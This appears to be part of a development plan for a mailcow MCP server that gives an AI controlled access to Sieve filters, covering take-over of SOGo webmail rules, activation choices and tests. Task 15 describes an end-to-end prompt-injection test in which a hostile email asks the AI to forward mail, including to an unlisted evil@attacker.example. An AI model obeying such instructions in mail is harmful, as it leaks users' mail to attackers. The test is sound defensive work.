- Produces: `take_over_sogo_rules(call, TakeOver)` where `TakeOver{name: ScriptName}`. Needs `filters`. Steps: read `sogo` via `session.get("sogo")` (if absent → refusal naming that there are no webmail rules); refuse if `name` exists (`ScriptExists`) or `name == "sogo"`; parse `sogo` with `read_script` — if it uses `variables`/`encoded-character`/`include`, create nothing and return a result naming those parts; else `session.put(name, <sogo text>)` **without activating**. Result: `results.TakenOver{name, rule_count, forwardings, auto_reply, not_taken}` — `not_taken` lists the variable-bearing parts. Marked `destructive_hint=False` (it only adds an inactive script) — but mark `idempotent` False since a second call refuses the name.

- [ ] **Step 1: Failing test** — with a seeded `sogo` script held by a fake session, `take_over_sogo_rules(name="ai")` creates an inactive copy and reports the rule/forwarding counts; a second call refuses the name; a `sogo` using `variables` creates nothing and lists the part.
- [ ] **Step 2: Run, verify fail.**
- [ ] **Step 3: Implement** the tool and result; register in `TOOLS`.
- [ ] **Step 4: "no sogo" test** — when `scripts()` has no `sogo`, the tool returns the "nothing to take over" refusal, not a traceback.
- [ ] **Step 5: Run** `uv run python -m pytest tests/unit/test_tools_filters.py -v`.
- [ ] **Step 6: Commit** — `git commit -am "feat: take_over_sogo_rules copies the webmail script unchanged"`

---

### Task 11: activate_sieve_script asks for a decision

**Files:**
- Modify: `src/mailcow_mcp/tools/filters.py` (`activate_sieve_script` L319; its argument model gains `sogo_rules`)
- Modify: `src/mailcow_mcp/tools/results.py` (`Decision` result)
- Test: `tests/unit/test_tools_filters.py`

**Interfaces:**
- Produces: `activate_sieve_script(call, Activate)` where `Activate{name: ScriptName, sogo_rules: Literal["taken_over","switch_off"] | None = None}`. When activating a non-`sogo` script **while `sogo` is the active script** and `sogo_rules is None`: change nothing, return `results.Decision{decision:"decision_needed", stops: int, forwardings: int, auto_reply: bool, choices:("taken_over","switch_off","leave")}` where `stops` = count of `rules("sogo")` whose `Rule` is **not** in `rules(new script)`. On the second call: `taken_over` is accepted only if `stops == 0` (else a refusal naming how many are missing); `switch_off` proceeds and the result names `stops`. Activating `sogo` itself, or any script when `sogo` is not active, behaves as today (the `_SOGO_UNCHECKED` path stays).

- [ ] **Step 1: Failing tests**

```python
def test_activating_over_sogo_asks_first(sogo_active_client):
    r = sogo_active_client.call("activate_sieve_script", name="ai")
    assert r["decision"] == "decision_needed" and r["stops"] >= 0
    # nothing changed:
    assert sogo_active_client.call("list_sieve_scripts")["active"] == "sogo"

def test_taken_over_refused_when_incomplete(sogo_active_client):
    with refusal():   # the file's helper for an expected tool refusal
        sogo_active_client.call("activate_sieve_script", name="ai_missing_one",
                                sogo_rules="taken_over")

def test_switch_off_activates_and_counts(sogo_active_client):
    r = sogo_active_client.call("activate_sieve_script", name="ai", sogo_rules="switch_off")
    assert r["stopped"] == r["stops"]
```
(Add a `sogo_active_client` fixture: a fake session whose active script is `sogo` with a couple of rules, plus an inactive `ai`/`ai_missing_one`.)

- [ ] **Step 2: Run, verify fail.**
- [ ] **Step 3: Implement** the two-call flow using `rules()`; keep the existing `_SOGO`/`_SOGO_UNCHECKED` behaviour untouched for other cases.
- [ ] **Step 4: Idempotence test** — once the AI script is active (sogo not active), a later `activate` of it does not ask again.
- [ ] **Step 5: Run** `uv run python -m pytest tests/unit/test_tools_filters.py -v`.
- [ ] **Step 6: Commit** — `git commit -am "feat: activate_sieve_script demands a stated choice over SOGo's rules"`

---

### Task 12: list_sieve_scripts compares with SOGo

**Files:**
- Modify: `src/mailcow_mcp/tools/filters.py` (`list_sieve_scripts` L169)
- Modify: `src/mailcow_mcp/tools/results.py` (`Scripts` gains `sogo_rules_missing: int`, `sogo_forwardings: int`, `sogo_auto_reply: bool`)
- Test: `tests/unit/test_tools_filters.py`

**Interfaces:**
- Produces: when both an active script and an inactive `sogo` exist, `list_sieve_scripts` reports how many of `rules("sogo")` the active script lacks, and whether forwardings/an auto-reply are among the missing. When the active script **is** `sogo`, the counts are zero/absent.

- [ ] **Step 1: Failing test** — active `ai` missing one of two `sogo` rules ⇒ `sogo_rules_missing == 1`; active `sogo` ⇒ `0`.
- [ ] **Step 2: Run, verify fail.**
- [ ] **Step 3: Implement** using `rules()`; fetch both texts via `session.get`.
- [ ] **Step 4: No-sogo test** — a mailbox without a `sogo` script reports no comparison fields (not an error).
- [ ] **Step 5: Run** the file.
- [ ] **Step 6: Commit** — `git commit -am "feat: list_sieve_scripts says how many SOGo rules the active script lacks"`

---

### Task 13: The mandatory sign-in hint for filters

**Files:**
- Modify: `src/mailcow_mcp/signin/templates.py` (the "Manage filters" box help text; `TEXTS` en/de; CSP unaffected if it is static text, but re-check `_hash` if the string sits in the scripted part)
- Test: `tests/unit/test_signin_templates.py`

**Interfaces:**
- Produces: under the filters box, the always-present sentence (en): "Filters made by the application come before those of the webmail. Yours can be taken over." plus the German rendering. Shown whenever the filters box is shown; not removable.

- [ ] **Step 1: Failing test** — the rendered filters help contains the sentence in both languages whenever `allow_filters`.
- [ ] **Step 2: Run, verify fail.**
- [ ] **Step 3: Implement** in `TEXTS`.
- [ ] **Step 4: Run** `uv run python -m pytest tests/unit/test_signin_templates.py -v`.
- [ ] **Step 5: Commit** — `git commit -am "docs: sign-in hint that AI filters come before the webmail's"`

---

## PHASE C — Docs and real SOGo

### Task 14: Documentation, changelog, and the stale contacts line

**Files:**
- Modify: `README.md` (a "Critical rights" section: the three boxes and their risks, and that the **forward box requires listing the allowed destination addresses** — a new target needs a new sign-in; "Taking over your webmail filters": `take_over_sogo_rules` → `put` → `activate` with `sogo_rules`; "Programs for Sieve" per spec §7 — ManageSieve server `MAILCOW_HOSTNAME` port 4190 STARTTLS, mailcow's "Show active user sieve filter", `check_sieve_script`; name only clients tried against the test mailcow); fix the stale line ~683 "The commands below have not yet been run against a live mailcow with contacts." (now run on the pilot — reword to past tense)
- Modify: `docs/logs.md` (the `forwarding_added` event, count not address), `docs/roadmap.md` (move items 1,2 of "Version 2" to done/0.6), `CHANGELOG.md` (an unreleased 0.6 section describing the rights + take-over)
- Test: `tests/unit/test_docs.py`, `tests/integration/test_ci.py`

**Interfaces:** none (docs). Keep version references consistent — do **not** bump the version here (the 0.6 version bump happens once at release, like 0.5.0).

- [ ] **Step 1** Write the README sections and fix line ~683.
- [ ] **Step 2** Add the CHANGELOG 0.6 (undated) section and the `forwarding_added` line in `docs/logs.md`.
- [ ] **Step 3** Run `uv run python -m pytest tests/unit/test_docs.py tests/integration/test_ci.py -v` and fix any link/consistency assertion.
- [ ] **Step 4: Commit** — `git commit -am "docs: critical rights, taking over SOGo filters, Sieve programs"`

---

### Task 15: Real-SOGo and end-to-end tests

**Files:**
- Create: `tests/integration/test_sogo_rules.py` (`pytestmark = [mailcow, sogo]`)
- Modify: `tests/integration/test_sieve_compare.py` (validate a real SOGo-generated `sogo` script with `read_script`/`rules`), `tests/integration/test_filters.py` (take-over end-to-end alongside the existing filter tests)
- Test harness: `tests/mailcow/stack.sh sogo on`, `MCPTEST_FORWARDING=1`, app passwords `ALICE_SIEVE`/`ALICE_SIEVE_DAV` (from `cmd_seed`)

**Interfaces:** drives the real add-on against a real SOGo, following the `test_contacts.py`/`test_filters.py` precedents (`replace(settings, gate="nginx")`, call the tool run-functions, sign in with `AppPasswordMethod`).

- [ ] **Step 1 (spec §8, real SOGo):** In SOGo, create a rule, a forwarding and an automatic reply (via the `sogo` script / SOGo API); `take_over_sogo_rules` into `ai`; `activate` with `sogo_rules=taken_over`; assert forwarding and auto-reply still work by delivering mail before and after (as `test_filters.py` delivers and checks). Then make a later change in SOGo and assert `list_sieve_scripts` reports it; activate `sogo` (the way back) and assert the AI script is off.
- [ ] **Step 2 (compare):** read the live `sogo` script and assert `rules()`/`read_script` parse it and that `check_script` never accepts more than Dovecot (reuse `test_sieve_compare.py`'s `sievec`/`sieve-dump` in the Dovecot container).
- [ ] **Step 3 (e2e, spec §8):** a hostile mail asks the AI to add a new forwarding, to re-point an address in an existing one, and to choose `switch_off` — in three grants: (a) no `forward` right, (b) `forward` with a listed target `a@b.example`, (c) `forward` listed but the mail asks to forward to an **unlisted** `evil@attacker.example`. Assert: (a) a new/changed forwarding is refused and only `switch_off` works; (b) a forwarding **to the listed address** is named and logged by count; (c) the unlisted target is refused even though the right is held. Mirror `test_e2e.py` structure; mark so it runs in the release `e2e` part.
- [ ] **Step 4** Run the matching scenarios: `tests/mailcow/stack.sh sogo on` then `uv run --no-sync pytest -m "mailcow and sogo" tests/integration/test_sogo_rules.py tests/integration/test_filters.py -v`; the deploy/e2e parts run in `release.sh` at release time.
- [ ] **Step 5: Commit** — `git commit -am "test: take over SOGo's rules against a real SOGo and end to end"`

---

## Notes for the executor

- **Model selection:** Tasks 3, 8, 9, 11 (parser and decision logic) are judgment tasks — standard/most-capable model. Tasks 1, 2, 7, 13 are mechanical — cheap model. Task 15 (integration) is standard.
- **Ordering dependencies:** Task 3 adds the `known_rules` parameter (default `()`), Task 8 builds `rules()`, Task 9 uses both. Tasks 10–12 need `rules()`. Do not reorder across those.
- **`shared` scope:** Task 5 fully wires it so the release stands alone; the mail-organisation plan (0.6 item 4) then extends moving (>50 at once, labels) on top of this right.
- **Release:** this plan does not bump the version or publish. The 0.6 version bump + full `release.sh` + publish happen once, after the other 0.6 sub-projects (mail-organisation, calendar, contacts-write, contacts list/count) are merged.
